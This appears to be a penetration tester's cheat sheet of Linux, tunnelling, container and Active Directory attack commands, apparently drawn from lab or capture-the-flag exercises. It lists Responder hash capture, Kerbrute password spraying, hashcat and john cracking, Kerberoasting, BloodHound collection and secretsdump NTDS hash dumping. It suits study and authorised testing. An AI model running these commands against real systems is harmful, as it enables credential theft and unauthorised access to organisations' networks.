######################################
##  	    	LINUX 				##
######################################

# list information about files that are currently opened by processes.
> lsof -i -P | grep LISTEN
		-i: specifies that the output should be limited to Internet-related files.
		-P: instructs lsof to not resolve port numbers to their corresponding service names. 

> ps -fC nginx
> ps -ef --forest


> 7z l backup.zip		# List files inside zip		
> 7z l -slt backup.zip 	# 7zip list files
> john --wordlist=/usr/share/wordlists/rockyou.txt hash


######################################
##  	    TUNNELING 				##
######################################

# Dynamic Port Forwarding
Att> ssh -fN -D 1080 root@<ip>
socks5 127.0.0.1	1080	#/etc/proxychains.conf
prxy_dns no 				#/etc/proxychains.conf ; if DNS isn't working properly

> proxychains kinit ray.duncan
> proxychains smbclient -k -L hope.windcorp.htb
> proxychains smbclient -k //hope.windcorp.htb/Shares #login to SMB Shares






######################################
##  	       WINDOWS 				##
######################################






######################################
##  	    CONTAINER 				##
######################################

# Interact with container from the host
> ls /proc/<pid>/root/	# will show FS inside container
> touch file.conf /proc/<pid>/root/etc/nginx.conf
> cat /proc/<pid>/environ


######################################
##  	       TOOLS 				##
######################################

# Linux TOOLS for AD
#########################
1.  BloodHound.py - Tool for enumerating Active Directory
2.  Impacket - numeration and attacks to remote access and everything in between.
3.  Kerbrute - Enumerating valid Active Directory usernames and performing password spraying attacks.
4.  Responder/Pretender - Perform poisoning attacks against various network protocols to gather password
			hashes for relaying attacks or offline password cracking.

5.  CrackMapExec - used with various protocols, including SMB, WinRM, LDAP, RDP, and more. 
6.  Rubeus - A C# toolkit for interacting with and abusing the Kerberos protocol.
7.  Certipy - Enumerating and attacking Active Directory Certificate Services (AD CS).
8.  PKINITtools - Various small tools for working with PKINIT (a pre-authentication mechanism for Kerberos 5).
9.  Hashcat - A tool for performing offline password cracking.
10. Evil-winrm - Remotely authenticating to hosts via WinRM using an NTLM password hash, 
			cleartext password, or Kerberos authentication.
		
		
# Windows TOOLS for AD
#########################
1. Mimikatz - Extracting password hashes and other credential information from Windows hosts.
2. PingCastle - An excellent tool for auditing Active Directory security from the top down.
3. Certify - A C# tool for enumerating and attacking AD CS, similar to Certipy.
4. PowerView - A powerful PowerShell tool for enumerating and attacking AD.
5. SharpHound - The C# data collector for the BloodHound tool.


> responder -I ens224 -A 						# Start Responder in analysis mode
> responder -I ens224 -w -d 					#Start network traffic response spoofing to gather NTLMv2 password hashes
> kerbrute userenum -d EMP.LOCAL --dc 172.16.5.5 users.txt -o kerb-results 			#Enumerate valid AD users for password spraying
> kerbrute passwordspray -d EMP.local --dc 172.16.5.5 valid_users.txt Welcome1 		# Perform a password spraying attack using the Kerbrute tool
> hashcat -m 5600 bsmith_ntlmv2 /rockyou.txt 	# Attempt to crack an NTLMv2 password hash gathered with Responder
> crackmapexec smb 172.16.5.5 -u avazquez -p Password123 --pass-pol # Enumerate the domain password policy using CrackMapExec
> crackmapexec smb 10.129.203.121 -u '' -p '' --users --export $(pwd)/users.txt 	#Check for SMB NULL sessions on a domain controller host and enumerate valid users
> enum4linux -P 172.16.5.5 						# Leverage an SMB NULL session on a DC host to verify the domain password policy
> Import-Module ActiveDirectory 				# Load the built-in AD PS module on a Windows host
> Get-ADUser -Filter * | select Name 			# List all domain users using the AD PS module Get-ADUser cmdlet and filter by the username
> Get-DomainUser * | Select-Object samaccountname,description 						# Check the description field of all domain users for sensitive data such as passwords
> GetUserSPNs.py -dc-ip 172.16.5.5 EMP.LOCAL/mholliday #Kerberoast from a Linux attack host
> bloodhound-python -d EMP.LOCAL -dc ACADEMY-EA-DC01 -c All -u bsmith -p Welcome1 	# Run the BloodHound Python version from a Linux attack host to map out the domain
> SharpHound.exe -c all --zipfilename emp_bloodhound 								# Run the SharpHound ingestor from a Windows attack host to map out the domain
> Invoke-BloodHound -CollectionMethod all -ZipFileName ilfreight_bloodhound 		# Run the SharpHound PS ingestor from a Windows attack host to map out the domain
> Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap # Kerberoast admin accounts using the Rubeus tool from a Windows attack host
> secretsdump.py -outputfile emp_hashes -just-dc EMP/adunn@172.16.5.5 -use-vss 		# Dump the NTDS AD DB to retrieve NTLM password hashes for all domain users for offline cracking
